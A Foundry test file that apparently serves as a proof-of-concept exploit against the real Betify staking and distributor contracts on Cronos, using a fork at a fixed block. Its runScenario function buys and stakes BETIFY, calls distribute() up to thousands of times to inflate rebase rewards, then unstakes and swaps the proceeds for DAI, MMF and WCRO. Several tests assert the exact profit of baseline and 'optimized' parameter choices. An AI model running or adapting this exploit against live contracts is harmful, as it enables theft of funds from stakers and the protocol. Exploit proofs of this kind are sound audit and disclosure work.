// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import "forge-std/Test.sol";

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IStaking {
    function stake(uint256, address) external returns (bool);
    function claim(address) external;
    function rebase() external;
    function unstake(uint256, bool) external;
    function epoch() external view returns (uint, uint, uint32, uint32);
}
interface IDistributor {
    function distribute() external returns (bool);
    function nextEpochTime() external view returns (uint32);
    function epochLength() external view returns (uint32);
}
interface IRouter {
    function swapExactTokensForTokens(uint256,uint256,address[] calldata,address,uint256) external returns (uint256[] memory);
}

contract Fresh126Test is Test {
    address constant BETIFY = 0xD465b6B4937D768075414D413e981Af0b49349Cc;
    address constant BETSLIP = 0x661AeCc6B62497cEad3d06eB4218743d55C5FA10;
    address constant STAKING = 0x335CAC92af7015BE7802170B62Ebc4C74900484d;
    address constant DISTRIBUTOR = 0x472B99F725A5000FF7d3CF22bc4F11c9Ec099E41;
    address constant DAI = 0xF2001B145b43032AAF5Ee2884e456CCd805F677D;
    address constant MMF = 0x97749c9B61F878a880DfE312d2594AE07AEd7656;
    address constant WCRO = 0x5C7F8A570d578ED84E63fdFA7b1eE72dEae1AE23;
    address constant ROUTER = 0x145677FC4d9b8F19B5D56d1820c48e0443049a30;
    address constant ATTACKER = address(0xA11CE);
    uint256 constant PIN = 113834900;

    IERC20 betify = IERC20(BETIFY);
    IERC20 dai = IERC20(DAI);
    IERC20 mmf = IERC20(MMF);
    IERC20 wcro = IERC20(WCRO);
    IStaking staking = IStaking(STAKING);
    IDistributor distributor = IDistributor(DISTRIBUTOR);
    IRouter router = IRouter(ROUTER);

    function setUp() public { vm.createSelectFork("https://cronos.drpc.org", PIN); }

    function test_live_state() public view {
        assertEq(distributor.nextEpochTime(), 1673575200);
        assertEq(distributor.epochLength(), 28800);
        assertEq(betify.totalSupply(), 1384440531754008);
        (uint256 en,uint256 ed,uint32 el,uint32 et) = staking.epoch();
        assertEq(en, 991); assertEq(ed, 3107998200495); assertEq(el, 28800); assertEq(et, 1673575200);
    }

    function runScenario(uint256 buyDai, uint256 N, uint256 mmfFracBps) internal returns (uint256 profitDai,uint256 wcroOut,uint256 netBetify,uint256 gasUsed) {
        deal(DAI, ATTACKER, buyDai);
        uint256 g0 = gasleft();
        vm.startPrank(ATTACKER);
        dai.approve(ROUTER, type(uint256).max);
        address[] memory pBuy = new address[](2); pBuy[0]=DAI; pBuy[1]=BETIFY;
        router.swapExactTokensForTokens(buyDai, 0, pBuy, ATTACKER, block.timestamp);
        uint256 bought = betify.balanceOf(ATTACKER);
        betify.approve(STAKING, type(uint256).max);
        staking.stake(bought, ATTACKER);
        vm.stopPrank();
        staking.rebase(); staking.rebase(); staking.rebase();
        staking.claim(ATTACKER);
        for (uint256 i = 0; i < N; i++) distributor.distribute();
        staking.rebase(); staking.rebase();
        uint256 sbet = IERC20(BETSLIP).balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        IERC20(BETSLIP).approve(STAKING, type(uint256).max);
        staking.unstake(sbet, false);
        netBetify = betify.balanceOf(ATTACKER);
        uint256 toMmf = (netBetify * mmfFracBps) / 10000;
        uint256 toDai = netBetify - toMmf;
        betify.approve(ROUTER, type(uint256).max);
        if (toDai > 0) {
            address[] memory pDai = new address[](2); pDai[0]=BETIFY; pDai[1]=DAI;
            router.swapExactTokensForTokens(toDai, 0, pDai, ATTACKER, block.timestamp);
        }
        if (toMmf > 0) {
            address[] memory pMmf = new address[](2); pMmf[0]=BETIFY; pMmf[1]=MMF;
            router.swapExactTokensForTokens(toMmf, 0, pMmf, ATTACKER, block.timestamp);
            uint256 mmfBal = mmf.balanceOf(ATTACKER);
            mmf.approve(ROUTER, type(uint256).max);
            address[] memory pMmfCro = new address[](2); pMmfCro[0]=MMF; pMmfCro[1]=WCRO;
            router.swapExactTokensForTokens(mmfBal, 0, pMmfCro, ATTACKER, block.timestamp);
        }
        wcroOut = wcro.balanceOf(ATTACKER);
        vm.stopPrank();
        profitDai = dai.balanceOf(ATTACKER) - buyDai;
        gasUsed = g0 - gasleft();
    }

    function test_dossier_baseline_0_2_dai_N3000() public {
        (uint256 pD,uint256 wc,uint256 nb,uint256 g) = runScenario(0.2e18, 3000, 0);
        emit log_named_uint("baseline_profit_dai_raw", pD);
        emit log_named_uint("baseline_wcro_raw", wc);
        emit log_named_uint("baseline_betify_net_raw", nb);
        emit log_named_uint("baseline_gas", g);
        assertGt(pD, 4.42e18);
        assertLt(pD, 4.43e18);
    }

    function test_optimized_20_dai_N1400_split4000() public {
        (uint256 pD,uint256 wc,uint256 nb,uint256 g) = runScenario(20e18, 1400, 4000);
        emit log_named_uint("opt_profit_dai_raw", pD);
        emit log_named_uint("opt_wcro_raw", wc);
        emit log_named_uint("opt_betify_net_raw", nb);
        emit log_named_uint("opt_gas", g);
        assertEq(pD, 4194653749311519821);
        assertEq(wc, 76005952214327127353);
    }

    function test_loop_gas_exceeds_block_limit() public {
        uint256 g0 = gasleft();
        for (uint256 i = 0; i < 1400; i++) distributor.distribute();
        uint256 g = g0 - gasleft();
        emit log_named_uint("loop1400_gas", g);
        assertGt(g, 60000000);
    }

    function test_negative_no_stake_no_gain() public {
        deal(DAI, ATTACKER, 20e18);
        uint256 beforeBal = dai.balanceOf(ATTACKER);
        for (uint256 i = 0; i < 100; i++) distributor.distribute();
        staking.rebase(); staking.rebase();
        assertEq(dai.balanceOf(ATTACKER), beforeBal);
        assertEq(betify.balanceOf(ATTACKER), 0);
    }
}
